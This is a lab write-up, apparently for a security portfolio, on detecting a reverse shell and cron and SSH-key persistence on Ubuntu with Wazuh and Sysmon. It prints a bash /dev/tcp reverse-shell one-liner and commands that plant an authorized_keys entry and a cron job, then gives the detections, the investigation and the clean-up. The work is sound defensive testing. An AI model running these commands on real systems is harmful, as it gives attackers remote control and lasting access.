# Scenario 4: Reverse shell and cron persistence

**Status:** attack run and detected on 31 Dec 2026 (Lagos)

**Goal:** show that Wazuh spots a shell sent back to the attacker, and a cron job added so they can return.

**MITRE ATT&CK:** [T1059.004, Unix Shell](https://attack.mitre.org/techniques/T1059/004/) and [T1053.003, Cron](https://attack.mitre.org/techniques/T1053/003/)

**Based on:** [Wazuh: detecting Linux persistence and reverse shells](https://documentation.wazuh.com/current/proof-of-concept-guide/detect-linux-persistence-reverse-shells.html)

## Setup

Wazuh's guide detects both techniques through Sysmon for Linux, so it must be on Ubuntu first.

1. Install Sysmon for Linux with the commands and `config.xml` from [the guide's Configuration section](https://documentation.wazuh.com/current/proof-of-concept-guide/detect-linux-persistence-reverse-shells.html#configuration).
2. Check that it runs. The output should be `active`:

   ```bash
   systemctl is-active sysmon
   ```

3. In **Threat Hunting > Findings**, search for `event.dataset: sysmon`. A `Configuration modified` finding shows that events arrive.

## Attack

| Item | Value |
| --- | --- |
| Date and start time | 31 Dec 2026, 00:42:13 UTC |
| Attacker | Simulated: commands run on Ubuntu itself, as someone who already has access |
| Victim | Ubuntu Server 26.04, 10.0.50.7 |

Wazuh's guide opens the shell to the same machine. I meant to send it to Kali instead, but used Ubuntu's own address by mistake (see the note below).

Three attacker actions were run on Ubuntu as the regular user `ubuntu`, following Wazuh's guide:

```bash
# Plant a spare SSH key for later access
ssh-keygen -q -t ed25519 -N "" -C poc-key -f /tmp/poc-key
mkdir -p ~/.ssh; cat /tmp/poc-key.pub | tee -a ~/.ssh/authorized_keys
# Add a cron job to run a script every 5 minutes
(crontab -l 2>/dev/null; echo "*/5 * * * * /tmp/update.sh") | crontab -
# Open a reverse shell (closes after 5 seconds)
timeout 5 bash -c 'bash -i >& /dev/tcp/10.0.50.7/4444 0>&1'
```

Note: the reverse shell was aimed at 10.0.50.7 (Ubuntu itself) by mistake. It got "Connection refused" because nothing was listening on port 4444 there. Aiming it at Kali would have failed too unless a listener was running on Kali. A real attacker starts a listener on their own machine first. This did not matter for detection: Wazuh flags the command, not whether it connected. `/tmp/update.sh` does not exist, so the cron job does nothing.

![The three attack commands on Ubuntu, ending in "Connection refused"](../screenshots/04-attack.png)

## Expected result

- `Linux reverse shell execution`
- `Linux cron/at persistence created`
- `SSH authorized_keys modified`

## Detection

All three were detected within about 8 seconds, through Sysmon and the built-in `linux` integration. The attack produced 8 Sysmon findings (the reverse shell and cron each matched more than one command line). The screenshot is filtered to Sysmon and shows 10, because 2 others came about four minutes before the attack.

![The reverse shell, cron and SSH-key findings](../screenshots/04-findings.png)

![The reverse shell finding's details: a Sysmon process event on ubuntu](../screenshots/04-reverse-detail.png)

| Field | Value in the finding |
| --- | --- |
| Finding title | Linux reverse shell execution - bash -c bash -i >& /dev/tcp/10.0.50.7/4444 0>&1 |
| Severity | high (cron is medium, SSH key is high) |
| `source.ip` | Not in the finding. The target is in the command line: 10.0.50.7 port 4444 |
| `user.name` | ubuntu |
| Time of finding | 00:42:21 UTC |
| Delay after the attack | About 8 seconds |

## Investigation

Questions to answer from the logs:

1. What does `process.command_line` show for the shell? `bash -c bash -i >& /dev/tcp/10.0.50.7/4444 0>&1`. Its parent process was `timeout`.
2. Which user opened it, and what address and port did it connect to? User `ubuntu`. It tried 10.0.50.7 port 4444 (aimed at Ubuntu itself by mistake; it should have been Kali 10.0.50.8).
3. Which user added the cron job, and what would it run? User `ubuntu`. It would run `/tmp/update.sh` every 5 minutes.
4. What order did the events happen in? All within a few seconds at 00:42:13 UTC: the SSH key, then the cron job, then the reverse shell.

The cron event is also the starting point for [the custom cron rule](../detections/02-cron-non-admin.md).

**Verdict:** The attacker was attempting three things:

1. Gain remote control of the Ubuntu machine through a reverse shell.
2. Maintain access by adding an SSH public key to `authorized_keys`.
3. Create persistence using a cron job that runs `/tmp/update.sh` every five minutes.

All three were true positives. The reverse shell itself failed to connect, but the persistence (the SSH key and the cron job) was planted. I did not test it: the key was never used to log in, and the cron job points to a script that does not exist. The SSH key is the most serious, because it could let the attacker back in even after the password is changed. First response: remove the key from `authorized_keys` and the cron job, then investigate how they got in.

## Gaps

The shell never connected, so this run shows that Wazuh detects the command, not a live remote session.

## Reset

Done on 31 Dec 2026, with the clean-up steps from Wazuh's guide:

```bash
sudo sysmon -u; sudo apt remove -y sysmonforlinux; sudo apt autoremove -y
crontab -l | grep -v "/tmp/update.sh" | crontab -
sed -i '/poc-key/d' ~/.ssh/authorized_keys
rm -f /tmp/poc-key /tmp/poc-key.pub
```
